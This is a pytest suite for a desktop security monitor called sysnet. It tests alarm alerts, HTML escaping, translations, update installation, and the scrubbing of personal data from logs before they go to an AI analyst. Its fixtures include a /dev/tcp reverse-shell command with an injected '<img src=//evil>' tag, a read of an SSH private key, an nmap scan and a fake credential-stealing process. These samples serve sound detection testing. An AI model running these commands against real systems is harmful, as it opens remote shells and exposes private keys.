import json
import time

import pytest
from test_app import make
from test_ioc import event, opened

from sysnet import ai, alarmwindow, eventlog, ioc, sysinfo, updates
from sysnet import app as A
from sysnet.conns import Flow, Snapshot
from sysnet.i18n import LANGUAGES, T


@pytest.fixture
def w(tmp_path, monkeypatch):
    T.set("en")
    w = make(tmp_path)
    w.told = []
    monkeypatch.setattr(w, "alert", lambda *a, **k: w.told.append((a, k)))
    monkeypatch.setattr(eventlog, "security", lambda s: [eventlog.Event(time.time(), 2, "sshd", "Failed password for <b>root</b> from 1.2.3.4 port 22")])
    monkeypatch.setattr(eventlog, "read", lambda s, level=4, most=9: [eventlog.Event(time.time(), 2, "x", "anna-pc /home/anna/x 192.168.1.9 <img src=x>")])
    yield w
    T.set("en")


def wait(page):
    end = time.monotonic() + 5
    while getattr(page, "busy", False) and time.monotonic() < end:
        A.QApplication.processEvents()
        time.sleep(0.01)
    A.QApplication.processEvents()


def test_signs_are_told_listed_and_explained(w):
    w.set_signs(ioc.of_command(event("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1 <img src=//evil>")))
    assert len(w.told) == 1 and w.told[0][1]["report"] == "alarms"
    w.set_signs(ioc.of_command(event("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1 <img src=//evil>")))
    assert len(w.told) == 1                                             # once is enough
    w.set_tell("ioc", False)
    w.set_signs([ioc.Sign("port", 3, "x", "8.8.8.8:4444 TCP")])
    assert len(w.told) == 1 and len(w.watchman.alarms.unseen()) == 2
    menu = w.build_menu(A.QMenu())
    assert any("(2)" in a.text() for a in menu.actions())
    w.open_from_alert("alarms")
    page = w._alarm_window.alarms
    assert page.table.rowCount() == 2 and w.watchman.alarms.unseen() == []
    page.search.setText("dev/tcp")
    assert page.table.rowCount() == 1 and "<img" not in page.text.toHtml() and "evil" in page.text.toPlainText()
    page.search.setText("")
    page.table.selectRow(next(y for y, e in enumerate(page.items) if e["kind"] == "port"))
    assert page.address(page.chosen()) == "8.8.8.8"
    page.known.click()
    assert next(e for e in page.items if e["kind"] == "port")["level"] == ioc.NOTE


def test_own_terminal_is_quiet_unless_wanted(w):
    w.set_signs(ioc.of_command(event("nmap -sS 10.0.0.1", hand=True)))
    assert w.told == [] and len(w.watchman.alarms.rows) == 1
    w.cfg.setValue("ioc_hand", True)
    w.set_signs(ioc.of_command(event("nmap -sS 10.0.0.2", hand=True)))
    assert len(w.told) == 1


def test_every_page_in_every_language(w):
    w.set_signs([ioc.Sign(k.removeprefix("i_"), 2, "x", "y", "T1", values={"gb": 1, "usual": 2, "percent": 3, "free": 4, "seconds": 5, "n": 6, "cpu": 7, "why": "w", "state": "s"})
                 for k in alarmwindow.TEXTS if k.startswith("i_") and not k.endswith("_why")])
    w.waiting = updates.Waiting([updates.Update("kernel", "2", "1", True, "system"), updates.Update("7-Zip", "2", "1", False, "winget", "7zip.7zip")], "9.9.9", "dnf", "x", True)
    for code in LANGUAGES:
        w.set_language(code)
        for tab in range(4):
            w.show_alarms(tab)
            page = w._alarm_window.pages[tab]
            if tab:
                wait(page)
            w._alarm_window.grab()
        for e in w.watchman.alarms.listed():
            shown = alarmwindow.title(e) + alarmwindow.reason(e)
            assert "{" not in shown, shown
        assert w._alarm_window.log.table.rowCount() == 1 and "<b>" in w._alarm_window.log.items[0].text and "<b>" in w._alarm_window.log.text.toPlainText()
        w.show_safety(3)
        assert w._safety_window.update_table.rowCount() == 2 and "9.9.9" in w._safety_window.sysnet_head.text()
        w._safety_window.grab()


def test_who_reached_for_what(w):
    w.flow_log.add(Snapshot([Flow("curl", "TCP", "8.8.8.8", 443)], seconds=3))
    w.watchman.take({"version": 1, "began": 1.0, "commands": [], "files": [opened(exe="/tmp/thief", at=time.time(), last=time.time())], "watched": 1})
    w.watch.take_eyes(set())
    w.watch.take_eyes({("camera", "cheese")})
    w.show_alarms(1)
    page = w._alarm_window.access
    wait(page)
    assert page.names[0] == "thief" and "cheese" in page.names and page.table.item(0, 6).text().startswith("Browser passwords")
    assert page.lines.rowCount() == 1 and "logins.json" in page.lines.item(0, 2).text()


def test_processor_and_memory_reach_the_list(w):
    w.processor = ioc.Processor(90, clock=iter(range(0, 100000, 10)).__next__)
    w.busiest = ("miner", 80.0)
    for _ in range(80):
        w.set_system(sysinfo.Look(cpu=100.0))
    assert [e["kind"] for e in w.watchman.alarms.rows] == ["cpu"] and "miner" in w.told[0][0][1]


def test_updates_are_offered_and_installed(w, monkeypatch):
    found = updates.Waiting([updates.Update("openssl", "2", "1", True, "system")], "", "dnf", "sudo dnf upgrade", True)
    w.set_updates(found)
    assert len(w.told) == 1 and w.told[0][1]["report"] == "updates"
    w.set_updates(found)
    assert len(w.told) == 1                                             # not every day
    asked = []
    monkeypatch.setattr(A.block, "ask_root", lambda *a, **k: asked.append(a) or (True, ""))
    monkeypatch.setattr(updates, "look", lambda: updates.Waiting([], "", "dnf", "x", True))
    w.show_safety(3)
    win = w._safety_window
    monkeypatch.setattr("sysnet.safetywindow.QMessageBox.question", lambda *a: A.QMessageBox.StandardButton.No)
    win.install("all")
    assert asked == []
    monkeypatch.setattr("sysnet.safetywindow.QMessageBox.question", lambda *a: A.QMessageBox.StandardButton.Yes)
    win.install("all")
    win.install("all")                                                  # a second click does nothing
    end = time.monotonic() + 5
    while (w.installing or w.updates_busy) and time.monotonic() < end:
        A.QApplication.processEvents()
        time.sleep(0.01)
    assert asked == [("update",)] and win.update_table.rowCount() == 0


def test_the_ai_sees_the_logs_but_not_the_person(w, monkeypatch):
    import getpass
    import platform
    monkeypatch.setattr(getpass, "getuser", lambda: "anna")
    monkeypatch.setattr(platform, "node", lambda: "anna-pc")
    w.set_ip("203.0.113.77", A.net.Geo("DE", "Munich", "X"))
    w.wifi = "Annas WLAN"
    w.set_signs([ioc.Sign("creds", 3, "cat", "cat /home/anna/.ssh/id_rsa 192.168.1.5 203.0.113.77 Annas WLAN 00:11:22:33:44:55", "T1552")])
    sent = {}
    monkeypatch.setattr(ai, "system_facts", dict)
    monkeypatch.setattr(ai, "connections", lambda *a: {})
    w.analyst.facts.connect(lambda text: sent.update(json.loads(text)))
    w.start_analysis(only_show=True)
    end = time.monotonic() + 8
    while not sent and time.monotonic() < end:
        A.QApplication.processEvents()
        time.sleep(0.01)
    assert {"alarms", "file_access", "watch_events", "event_log", "event_log_security", "open_doors", "disks", "updates"} <= set(sent)
    text = json.dumps(sent, ensure_ascii=False)
    for secret in ("anna", "Annas", "192.168.1", "203.0.113.77", "00:11:22"):
        assert secret not in text, secret
    assert sent["alarms"][0]["technique"] == "T1552" and sent["event_log_security"][0]["known_as"] == "wrong"
    for part in ai.PARTS:
        w.cfg.setValue("ai_part_" + part, False)
    sent.clear()
    w.start_analysis(only_show=True)
    end = time.monotonic() + 8
    while not sent and time.monotonic() < end:
        A.QApplication.processEvents()
        time.sleep(0.01)
    assert not {"alarms", "file_access", "watch_events", "event_log", "open_doors", "updates"} & set(sent)


def test_grade_and_price(w):
    report = ai.parse_report(json.dumps({"summary": "s", "grade": 140, "grade_why": "<b>x</b>", "attack": {"verdict": "likely", "text": "t"}, "problems": [], "reviewed": [], "history": "", "actions": [],
                                         "improvements": [{"title": "a", "why": "b", "how": ["c"], "area": "speed"}]}))
    assert report["grade"] == 100 and ai.parse_report('{"summary": "s", "problems": []}')["grade"] is None
    w.cfg.setValue("ai_key_claude", True)
    assert not w.ai_part("events")                                       # connected before there was all this: asked first
    w.cfg.setValue("ai_more", True)
    assert w.ai_part("events")
    w.ai_done({**report, "grade": 82, "tokens": [50_000, 5_000]}, "", False)
    assert w.ai_badge()[0] == "82"
    w.show_ai()
    page = w._ai_window
    assert "82" in page.view.toPlainText() and "Attack likely" in page.view.toPlainText() and "<b>x</b>" in page.view.toPlainText()
    assert page.hours.currentData() == 1 and page.price.text() == "about $5.40 a month"
    assert A.store.Reports(w.folder).data[-1]["grade"] == 82
    assert ai.cost("gpt-6-luna", 1) is None and round(ai.cost("claude-haiku-5-5", 1, [200_000, 1000]), 2) == 73.8
